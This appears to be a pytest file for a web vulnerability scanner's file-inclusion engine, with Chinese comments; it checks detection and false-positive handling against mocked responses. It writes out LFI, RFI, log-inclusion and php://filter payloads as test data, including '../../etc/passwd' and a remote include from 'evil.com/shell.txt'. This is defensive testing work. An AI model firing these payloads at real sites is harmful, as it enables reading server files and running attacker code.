import sys
import os
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pytest
from unittest.mock import AsyncMock, patch
from core.vuln_engine.file_include_engine import FileInclusionEngine
from core.payload_transformer import PayloadLibrary


@pytest.fixture
def engine():
    return FileInclusionEngine()


@pytest.mark.asyncio
async def test_lfi_detection(engine):
    """LFI 检测：响应包含 /etc/passwd 特征"""
    target = "http://example.com/index.php?file=test"
    with patch.object(engine, '_fetch', new_callable=AsyncMock) as mock_fetch:
        async def side_effect(session, url, *args, **kwargs):
            if url == target:
                return ("", 200)
            return ("root:x:0:0:root:/root:/bin/bash\n", 200)
        mock_fetch.side_effect = side_effect
        with patch.object(PayloadLibrary, 'payloads') as mock_payloads:
            mock_payloads.return_value = [{"payload": "../../etc/passwd", "type": "lfi"}]
            with patch.object(engine.transformer, 'generate_variants', return_value=["../../etc/passwd"]):
                result = await engine.scan(target)
                assert result["evidence"] is not None
                assert "本地文件包含" in result["detail"]


@pytest.mark.asyncio
async def test_lfi_no_false_positive(engine):
    """防误报：基线已有特征不应报告"""
    target = "http://example.com/index.php?file=test"
    with patch.object(engine, '_fetch', new_callable=AsyncMock) as mock_fetch:
        mock_fetch.return_value = ("root:x:0:0:root:/root:/bin/bash\n", 200)
        with patch.object(PayloadLibrary, 'payloads') as mock_payloads:
            mock_payloads.return_value = [{"payload": "../../etc/passwd", "type": "lfi"}]
            with patch.object(engine.transformer, 'generate_variants', return_value=["../../etc/passwd"]):
                result = await engine.scan(target)
                assert result["evidence"] is None
                assert "未发现" in result["detail"]


@pytest.mark.asyncio
async def test_rfi_detection(engine):
    """RFI 检测：响应包含 PHP 代码"""
    target = "http://example.com/index.php?file=test"
    with patch.object(engine, '_fetch', new_callable=AsyncMock) as mock_fetch:
        async def side_effect(session, url, *args, **kwargs):
            if url == target:
                return ("", 200)
            return ("<?php phpinfo(); ?>", 200)
        mock_fetch.side_effect = side_effect
        with patch.object(PayloadLibrary, 'payloads') as mock_payloads:
            mock_payloads.return_value = [{"payload": "http://evil.com/shell.txt", "type": "rfi"}]
            with patch.object(engine.transformer, 'generate_variants', return_value=["http://evil.com/shell.txt"]):
                result = await engine.scan(target)
                assert result["evidence"] is not None
                assert "远程文件包含" in result["detail"]


@pytest.mark.asyncio
async def test_log_inclusion(engine):
    """日志包含：响应包含 PHP 错误"""
    target = "http://example.com/index.php?file=test"
    with patch.object(engine, '_fetch', new_callable=AsyncMock) as mock_fetch:
        async def side_effect(session, url, *args, **kwargs):
            if url == target:
                return ("", 200)
            return ("PHP Warning: include(/var/log/apache2/access.log): failed", 200)
        mock_fetch.side_effect = side_effect
        with patch.object(PayloadLibrary, 'payloads') as mock_payloads:
            mock_payloads.return_value = [{"payload": "/var/log/apache2/access.log", "type": "log_inclusion"}]
            with patch.object(engine.transformer, 'generate_variants', return_value=["/var/log/apache2/access.log"]):
                result = await engine.scan(target)
                assert result["evidence"] is not None
                assert "日志文件包含" in result["detail"]


@pytest.mark.asyncio
async def test_wrapper_php_filter(engine):
    """伪协议 php://filter 解码验证"""
    target = "http://example.com/index.php?file=test"
    encoded = "cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaAo="
    with patch.object(engine, '_fetch', new_callable=AsyncMock) as mock_fetch:
        async def side_effect(session, url, *args, **kwargs):
            if url == target:
                return ("", 200)
            return (encoded, 200)
        mock_fetch.side_effect = side_effect
        with patch.object(PayloadLibrary, 'payloads') as mock_payloads:
            mock_payloads.return_value = [{"payload": "php://filter/read=convert.base64-encode/resource=/etc/passwd", "type": "wrapper"}]
            with patch.object(engine.transformer, 'generate_variants', return_value=["php://filter/read=convert.base64-encode/resource=/etc/passwd"]):
                result = await engine.scan(target)
                assert result["evidence"] is not None
                assert "伪协议" in result["detail"]


@pytest.mark.asyncio
async def test_no_params(engine):
    """无参数时返回未发现"""
    target = "http://example.com/index.html"
    result = await engine.scan(target)
    assert result["evidence"] is None
    assert "未发现可测试参数" in result["detail"]